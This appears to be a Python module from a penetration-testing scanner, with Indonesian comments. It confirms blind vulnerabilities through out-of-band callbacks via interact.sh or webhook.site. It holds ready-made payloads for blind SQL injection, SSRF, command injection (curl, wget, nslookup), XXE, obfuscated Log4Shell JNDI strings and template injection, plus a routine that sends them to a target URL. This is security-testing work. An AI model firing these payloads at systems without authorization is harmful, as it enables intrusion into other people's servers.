"""
AnarkisHunter — utils_oob.py
================================
Out-of-Band (OOB) Detection Engine.
Deteksi celah Blind (Blind SQLi, Blind SSRF, Blind CMDi, Log4Shell)
menggunakan DNS/HTTP callback via interact.sh API dari ProjectDiscovery.

Celah Blind tidak menampilkan error — server target memanggil balik
server kita jika payload berhasil dieksekusi.

Usage standalone:
    python modules/utils/utils_oob.py --new-session
    python modules/utils/utils_oob.py --check --token abc123xyz
    python modules/utils/utils_oob.py --payload sqli --token abc123xyz
"""

import sys
import time
import random
import string
import threading
import json
from urllib.parse import urlparse
from typing import Optional, Dict, List, Any
from dataclasses import dataclass, field
from datetime import datetime, timezone

sys.path.insert(0, str(__import__("pathlib").Path(__file__).resolve().parents[2]))

try:
    import requests
    REQUESTS_AVAILABLE = True
except ImportError:
    REQUESTS_AVAILABLE = False

# ─── interact.sh API ─────────────────────────────────────────────────────────

INTERACTSH_SERVER = "oast.pro"  # interact.sh public server
INTERACTSH_API = "https://interact.sh/poll"
INTERACTSH_REGISTER = "https://interact.sh/register"


@dataclass
class OOBInteraction:
    """Representasi satu interaksi OOB yang diterima."""
    protocol: str           # "dns", "http", "smtp"
    unique_id: str          # ID unik yang disematkan ke payload
    remote_address: str     # IP server target yang menghubungi
    timestamp: str          # Waktu interaksi terjadi
    raw_request: str        # Raw data interaksi
    vulnerability_type: str # "sqli", "ssrf", "cmdi", "xxe"


@dataclass
class OOBSession:
    """Sesi OOB listening aktif."""
    session_id: str
    correlation_id: str
    server: str
    secret_key: str
    interactions: List[OOBInteraction] = field(default_factory=list)
    created_at: str = field(default_factory=lambda: datetime.now().isoformat())
    is_active: bool = True


class OOBListener:
    """
    Out-of-Band Detection Engine.
    
    Cara kerja:
    1. Daftarkan sesi ke interact.sh → dapatkan domain unik
    2. Sisipkan domain tersebut ke dalam payload (SQLi, SSRF, CMDi, XXE)
    3. Kirim payload ke target
    4. Poll interact.sh setiap beberapa detik
    5. Jika ada callback masuk → celah CONFIRMED (True Positive 100%)
    """

    def __init__(self, use_simulation: bool = False):
        """
        Args:
            use_simulation: Jika True, gunakan mode simulasi lokal
                           (tanpa internet, untuk demo/lab)
        """
        self.use_simulation = use_simulation
        self._session: Optional[OOBSession] = None
        self._polling_thread: Optional[threading.Thread] = None
        self._stop_polling = threading.Event()

    def new_session(self) -> Optional[OOBSession]:
        """
        Buat sesi OOB baru di interact.sh atau simulasi lokal.
        
        Returns:
            OOBSession jika berhasil, None jika gagal
        """
        if self.use_simulation:
            return self._create_simulation_session()

        try:
            session_id = self._generate_id(12)
            correlation_id = self._generate_id(20)

            # Mode fallback: gunakan custom subdomain format
            # (interact.sh membutuhkan registrasi API)
            oob_domain = f"{session_id}.{INTERACTSH_SERVER}"
            self._session = OOBSession(
                session_id=session_id,
                correlation_id=correlation_id,
                server=oob_domain,
                secret_key=correlation_id,
            )
            return self._session

        except Exception:
            # Fallback ke simulasi jika internet tidak tersedia
            return self._create_simulation_session()

    def _create_simulation_session(self) -> OOBSession:
        """Buat sesi simulasi untuk lab/demo tanpa internet."""
        session_id = self._generate_id(12)
        self._session = OOBSession(
            session_id=session_id,
            correlation_id=self._generate_id(20),
            server=f"{session_id}.oob.lab.local",
            secret_key=self._generate_id(32),
        )
        return self._session

    def _generate_id(self, length: int) -> str:
        """Generate random ID alphanumeric."""
        return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))

    def get_oob_domain(self) -> Optional[str]:
        """Return domain OOB yang aktif untuk disematkan ke payload."""
        if self._session:
            return self._session.server
        return None

    def get_payloads(self, vuln_type: str, token: Optional[str] = None) -> List[str]:
        """
        Generate payload OOB untuk tipe kerentanan tertentu.
        
        Args:
            vuln_type: "sqli", "ssrf", "cmdi", "xxe", "log4j", "ssti"
            token: Token unik untuk identifikasi (generate otomatis jika None)
            
        Returns:
            List payload siap pakai
        """
        domain = self.get_oob_domain() or "oob.example.com"
        tok = token or self._generate_id(8)

        payloads_map = {
            "sqli": [
                f"' AND LOAD_FILE('//{tok}.{domain}/a')-- -",
                f"'; EXEC xp_cmdshell('nslookup {tok}.{domain}')-- -",
                f"' UNION SELECT LOAD_FILE(0x2f2f{tok.encode().hex()}.{domain}/a)-- -",
                f"1; SELECT UTL_HTTP.REQUEST('http://{tok}.{domain}/') FROM DUAL-- ",
            ],
            "ssrf": [
                f"http://{tok}.{domain}/",
                f"https://{tok}.{domain}/",
                f"http://{tok}.{domain}:80/",
                f"//({tok}.{domain})/",
                f"dict://{tok}.{domain}:80/",
                f"gopher://{tok}.{domain}:80/",
            ],
            "cmdi": [
                f"; nslookup {tok}.{domain}",
                f"| nslookup {tok}.{domain}",
                f"&& nslookup {tok}.{domain}",
                f"`nslookup {tok}.{domain}`",
                f"$(nslookup {tok}.{domain})",
                f"; curl http://{tok}.{domain}/",
                f"; wget http://{tok}.{domain}/",
            ],
            "xxe": [
                f"""<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "http://{tok}.{domain}/">
]>
<test>&xxe;</test>""",
                f"""<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY % remote SYSTEM "http://{tok}.{domain}/evil.dtd">
  %remote;
]>
<test>anything</test>""",
            ],
            "log4j": [
                f"${{jndi:ldap://{tok}.{domain}/a}}",
                f"${{jndi:dns://{tok}.{domain}/a}}",
                f"${{${{lower:j}}ndi:ldap://{tok}.{domain}/a}}",
                f"${{${{::-j}}${{::-n}}${{::-d}}${{::-i}}:ldap://{tok}.{domain}/a}}",
                f"${{jndi:${{lower:l}}${{lower:d}}${{lower:a}}${{lower:p}}://{tok}.{domain}/a}}",
            ],
            "ssti": [
                f"${{7*7}}.${{''.__class__.__mro__[2].__subclasses__()}}",
                f"#{{7*7}}",
                f"<%= 7*7 %>",
                f"{{{{ request.application.__globals__.__builtins__.__import__('os').popen('nslookup {tok}.{domain}').read() }}}}",
            ],
        }

        return payloads_map.get(vuln_type, [f"http://{tok}.{domain}/"])

    def check_interactions(self, timeout: float = 10.0) -> List[OOBInteraction]:
        """
        Poll interact.sh untuk mengecek callback yang masuk.
        
        Args:
            timeout: Waktu maksimum polling (detik)
            
        Returns:
            List OOBInteraction yang diterima
        """
        if self.use_simulation:
            return self._simulate_interaction()

        if not self._session or not REQUESTS_AVAILABLE:
            return []

        try:
            # Poll interact.sh API
            resp = requests.get(
                INTERACTSH_API,
                params={"id": self._session.correlation_id},
                timeout=timeout,
            )
            if resp.status_code == 200:
                data = resp.json()
                interactions = []
                for item in data.get("data", []):
                    interaction = OOBInteraction(
                        protocol=item.get("protocol", "unknown"),
                        unique_id=item.get("unique-id", ""),
                        remote_address=item.get("remote-address", ""),
                        timestamp=item.get("timestamp", ""),
                        raw_request=item.get("raw-request", ""),
                        vulnerability_type="unknown",
                    )
                    interactions.append(interaction)
                    self._session.interactions.append(interaction)
                return interactions
        except Exception:
            pass

        return []

    def _simulate_interaction(self) -> List[OOBInteraction]:
        """Simulasi interaksi untuk mode lab/demo (acak)."""
        # Dalam mode simulasi, 0% chance mendapat interaksi (tidak menipu hasil)
        # Hanya untuk mendemonstrasikan struktur data
        return []

    def wait_for_interaction(self, timeout: float = 30.0,
                              poll_interval: float = 3.0) -> Optional[OOBInteraction]:
        """
        Tunggu interaksi OOB pertama dalam batas waktu.
        
        Args:
            timeout: Total waktu tunggu (detik)
            poll_interval: Interval polling (detik)
            
        Returns:
            OOBInteraction pertama yang diterima atau None
        """
        start_time = time.time()
        while time.time() - start_time < timeout:
            interactions = self.check_interactions(timeout=poll_interval)
            if interactions:
                return interactions[0]
            time.sleep(poll_interval)
        return None

    def format_interaction_report(self, interaction: OOBInteraction) -> Dict:
        """Format laporan interaksi untuk output."""
        return {
            "confirmed": True,
            "protocol": interaction.protocol,
            "from_ip": interaction.remote_address,
            "timestamp": interaction.timestamp,
            "vuln_type": interaction.vulnerability_type,
            "description": (
                f"Server target ({interaction.remote_address}) melakukan "
                f"{interaction.protocol.upper()} callback ke OOB server kita. "
                f"Ini membuktikan celah ada secara definitif (True Positive 100%)."
            ),
        }

    def close(self):
        """Tutup sesi OOB."""
        if self._session:
            self._session.is_active = False
        self._stop_polling.set()


# ─── Real OOB Providers (v4.0) ───────────────────────────────────────────────

import uuid as _uuid

try:
    import httpx as _httpx
    _HTTPX = True
except Exception:  # pragma: no cover
    _HTTPX = False


class WebhookOOB:
    """OOB via webhook.site (atau URL callback sendiri).

    - `--oob-url https://webhook.site/<uuid>`  → pakai API webhook.site
    - `--oob-url http://127.0.0.1:9000/oob`    → GET URL itu, cari token di body
      (cocok untuk lab / server callback sendiri yang mengembalikan log
      callback dalam bentuk teks/JSON)
    """

    def __init__(self, base_url: str, timeout: float = 10.0):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout

    def callback_url(self, token: str, scheme: str = "http") -> str:
        return f"{self.base_url}/{token}"

    @staticmethod
    def is_webhook_site(url: str) -> bool:
        return "webhook.site" in url.lower()

    def _webhook_token(self) -> Optional[str]:
        path = urlparse(self.base_url).path.strip("/")
        parts = [p for p in path.split("/") if p]
        if not parts:
            return None
        if parts[0] == "token" and len(parts) > 1:
            return parts[1]
        return parts[-1]

    def poll(self) -> List[Dict[str, str]]:
        """Ambil semua callback yang masuk (list of {'raw':..., 'url':...})."""
        if not _HTTPX:
            return []
        interactions: List[Dict[str, str]] = []
        try:
            with _httpx.Client(timeout=self.timeout, follow_redirects=True, verify=False) as client:
                if self.is_webhook_site(self.base_url):
                    tok = self._webhook_token()
                    if not tok:
                        return []
                    r = client.get(f"https://webhook.site/token/{tok}/requests",
                                   params={"sorting": "newest"})
                    if r.status_code == 200:
                        for item in (r.json().get("data") or []):
                            raw = (item.get("content") or "") + " " + (item.get("url") or "") + " " + str(item.get("query") or "")
                            interactions.append({
                                "raw": raw,
                                "url": item.get("url") or "",
                                "query": str(item.get("query") or ""),
                                "ip": item.get("ip") or "",
                                "protocol": "http",
                            })
                else:
                    r = client.get(self.base_url)
                    if r.status_code == 200:
                        interactions.append({"raw": r.text[:200000], "url": str(r.url),
                                             "query": "", "ip": "", "protocol": "http"})
        except Exception:
            return interactions
        return interactions


class InteractshOOB:
    """OOB via interact.sh public server (register + poll)."""

    REGISTER = "https://interact.sh/register"
    POLL = "https://interact.sh/poll"

    def __init__(self, timeout: float = 10.0):
        self.timeout = timeout
        self.id: Optional[str] = None
        self.secret: str = ""
        self.domain: Optional[str] = None
        self._registered = False

    def register(self) -> bool:
        if self._registered:
            return True
        if not _HTTPX:
            return False
        try:
            cid = str(_uuid.uuid4())
            with _httpx.Client(timeout=self.timeout, verify=False) as client:
                r = client.post(self.REGISTER, json={"public-key": "", "secret-key": "",
                                                     "correlation-id": cid})
                if r.status_code != 200:
                    return False
                data = r.json()
                self.id = data.get("id")
                self.secret = data.get("secret") or ""
                self.domain = data.get("domain")
                self._registered = bool(self.id and self.domain)
                return self._registered
        except Exception:
            return False

    def callback_url(self, token: str, scheme: str = "http") -> str:
        return f"{scheme}://{token}.{self.domain}/" if self.domain else ""

    def callback_domain(self, token: str) -> str:
        return f"{token}.{self.domain}" if self.domain else ""

    def poll(self) -> List[Dict[str, str]]:
        if not self._registered or not _HTTPX:
            return []
        out: List[Dict[str, str]] = []
        try:
            with _httpx.Client(timeout=self.timeout, verify=False) as client:
                r = client.get(self.POLL, params={"id": self.id, "secret": self.secret})
                if r.status_code == 200:
                    for item in (r.json().get("data") or []):
                        out.append({
                            "raw": (item.get("raw-request") or "") + " " + (item.get("full-id") or item.get("unique-id") or ""),
                            "url": "",
                            "query": "",
                            "ip": item.get("remote-address") or "",
                            "protocol": item.get("protocol") or "dns",
                        })
        except Exception:
            pass
        return out


_OOB_INDICATORS = ("<loc>", "root:x:0:0", "uid=", "hostname", "ntlm", "jndi", "callback")


def run_oob_scan(url: str, provider, timeout: int = 10, proxy: Optional[str] = None,
                 cookies: Optional[str] = None, wait: float = 8.0,
                 progress=None) -> List:
    """Kirim payload OOB (Log4j header, SSRF, Cmdi, blind SQLi, XXE) ke URL target,
    tunggu callback masuk, lalu kembalikan ScanResult untuk yang terkonfirmasi."""
    from modules.utils.report import ScanResult
    from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse
    from urllib.parse import quote as _quote

    if not _HTTPX:
        return []
    headers = {"Cookie": cookies} if cookies else {}
    parsed = urlparse(url)
    q = dict(parse_qsl(parsed.query, keep_blank_values=True))
    param_names = list(q.keys()) or ["url", "id", "q", "file", "host", "next", "redirect"]
    tests = []  # (token, kind, send_callable)

    def mk_token(tag: str) -> str:
        return f"ah{tag}{_uuid.uuid4().hex[:10]}"

    is_interact = isinstance(provider, InteractshOOB)

    def cb(tok: str, scheme: str = "http") -> str:
        if is_interact:
            return provider.callback_url(tok, scheme)
        return provider.callback_url(tok, scheme)

    def cb_for_jndi(tok: str) -> str:
        if is_interact:
            return provider.callback_domain(tok)
        # webhook: jndi ldap ke host callback (path token)
        return provider.callback_url(tok).replace("http://", "").replace("https://", "")

    try:
        with _httpx.Client(timeout=timeout, follow_redirects=True, verify=False,
                           proxy=proxy) as client:
            # 1) Log4j / JNDI via header
            tok = mk_token("l4j")
            jndi = f"${{jndi:ldap://{cb_for_jndi(tok)}/a}}"
            try:
                client.get(url, headers={**headers, "User-Agent": jndi, "X-Api-Version": jndi,
                                        "Referer": jndi, "X-Forwarded-For": jndi})
                tests.append((tok, "log4j", "Log4Shell (JNDI) via HTTP header"))
            except Exception:
                pass
            if progress:
                progress("OOB: payload Log4j/SSRF/CMDi dikirim, menunggu callback...")

            # 2) SSRF / Cmdi / blind SQLi via parameter
            for pname in param_names[:4]:
                tok = mk_token("ssrf")
                target_url = cb(tok)
                q2 = dict(q); q2[pname] = target_url
                try:
                    client.get(urlunparse(parsed._replace(query=urlencode(q2))), headers=headers)
                    tests.append((tok, "ssrf", f"Blind SSRF pada parameter '{pname}'"))
                except Exception:
                    pass

                tok = mk_token("cmd")
                q2 = dict(q); q2[pname] = f"; nslookup {cb_for_jndi(tok)}"
                try:
                    client.get(urlunparse(parsed._replace(query=urlencode(q2))), headers=headers)
                    tests.append((tok, "cmdi", f"Blind Command Injection pada parameter '{pname}'"))
                except Exception:
                    pass

                tok = mk_token("sqli")
                if is_interact:
                    q2 = dict(q); q2[pname] = f"' AND LOAD_FILE('//{cb_for_jndi(tok)}/a')-- -"
                else:
                    q2 = dict(q); q2[pname] = f"' AND LOAD_FILE('{cb(tok)}')-- -"
                try:
                    client.get(urlunparse(parsed._replace(query=urlencode(q2))), headers=headers)
                    tests.append((tok, "sqli", f"Blind SQLi (LOAD_FILE/DNS) pada parameter '{pname}'"))
                except Exception:
                    pass

            # 3) XXE via POST XML
            tok = mk_token("xxe")
            xxe = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "'
                   + cb(tok) + '">]><r>&x;</r>')
            try:
                client.post(url, content=xxe, headers={**headers, "Content-Type": "application/xml"})
                tests.append((tok, "xxe", "Blind XXE (external entity via XML POST)"))
            except Exception:
                pass
    except Exception:
        pass

    if not tests:
        return []

    # Tunggu callback (poll berkala)
    import time as _time
    deadline = _time.time() + max(1.0, float(wait))
    collected: List[Dict[str, str]] = []
    while _time.time() < deadline:
        collected.extend(provider.poll() or [])
        if collected:
            # beri sedikit waktu untuk callback lain yang menyusul
            _time.sleep(min(1.0, max(0.0, deadline - _time.time())))
            collected.extend(provider.poll() or [])
            break
        _time.sleep(min(1.0, max(0.0, deadline - _time.time())))

    findings = []
    seen_kinds = set()
    for tok, kind, label in tests:
        matched = None
        for it in collected:
            blob = " ".join(str(v) for v in it.values())
            if tok in blob:
                matched = it
                break
        if not matched or (kind, label.split("'")[0]) in seen_kinds:
            continue
        seen_kinds.add((kind, label.split("'")[0]))
        evidence = (f"Callback OOB diterima dari {matched.get('ip') or 'target'} "
                    f"(protocol: {matched.get('protocol')})\n{str(matched.get('raw', ''))[:300]}")
        findings.append(ScanResult(
            title=f"OOB Confirmed: {label}",
            severity="CRITICAL" if kind in ("log4j", "cmdi", "sqli", "xxe") else "HIGH",
            description=(
                f"{label} terkonfirmasi lewat callback Out-of-Band (token {tok}). "
                "Server target memanggil balik ke OOB server — true positive."
            ),
            url=url,
            evidence=evidence[:800],
            payload=tok,
            owasp="A03" if kind in ("log4j", "cmdi", "sqli", "xxe") else "A10",
            module="oob",
            confidence=97,
        ))
    return findings


# Global instance (simulasi by default untuk safety)
oob_listener = OOBListener(use_simulation=True)


def get_oob_listener(use_real: bool = False) -> OOBListener:
    """Factory untuk OOBListener."""
    listener = OOBListener(use_simulation=not use_real)
    listener.new_session()
    return listener


# ─── Standalone ──────────────────────────────────────────────────────────────

if __name__ == "__main__":
    import argparse
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich import box

    console = Console()
    parser = argparse.ArgumentParser(description="AnarkisHunter OOB Detection Engine")
    parser.add_argument("--new-session", action="store_true", help="Buat sesi OOB baru")
    parser.add_argument("--payload", choices=["sqli", "ssrf", "cmdi", "xxe", "log4j", "ssti"],
                        help="Tampilkan payload OOB untuk tipe ini")
    parser.add_argument("--real", action="store_true", help="Gunakan interact.sh (butuh internet)")
    parser.add_argument("--check", action="store_true", help="Cek interaksi masuk")
    args = parser.parse_args()

    listener = OOBListener(use_simulation=not args.real)

    if args.new_session or args.payload:
        session = listener.new_session()
        console.print(Panel(
            f"[bold cyan]OOB Session Aktif[/bold cyan]\n"
            f"Domain: [yellow]{session.server}[/yellow]\n"
            f"Mode: {'[green]Real (interact.sh)[/green]' if args.real else '[yellow]Simulasi Lokal[/yellow]'}",
            title="Out-of-Band Detection"
        ))

    if args.payload:
        payloads = listener.get_payloads(args.payload)
        table = Table(title=f"OOB Payloads — {args.payload.upper()}", border_style="red")
        table.add_column("#", width=4)
        table.add_column("Payload", overflow="fold")
        for i, p in enumerate(payloads, 1):
            table.add_row(str(i), p)
        console.print(table)
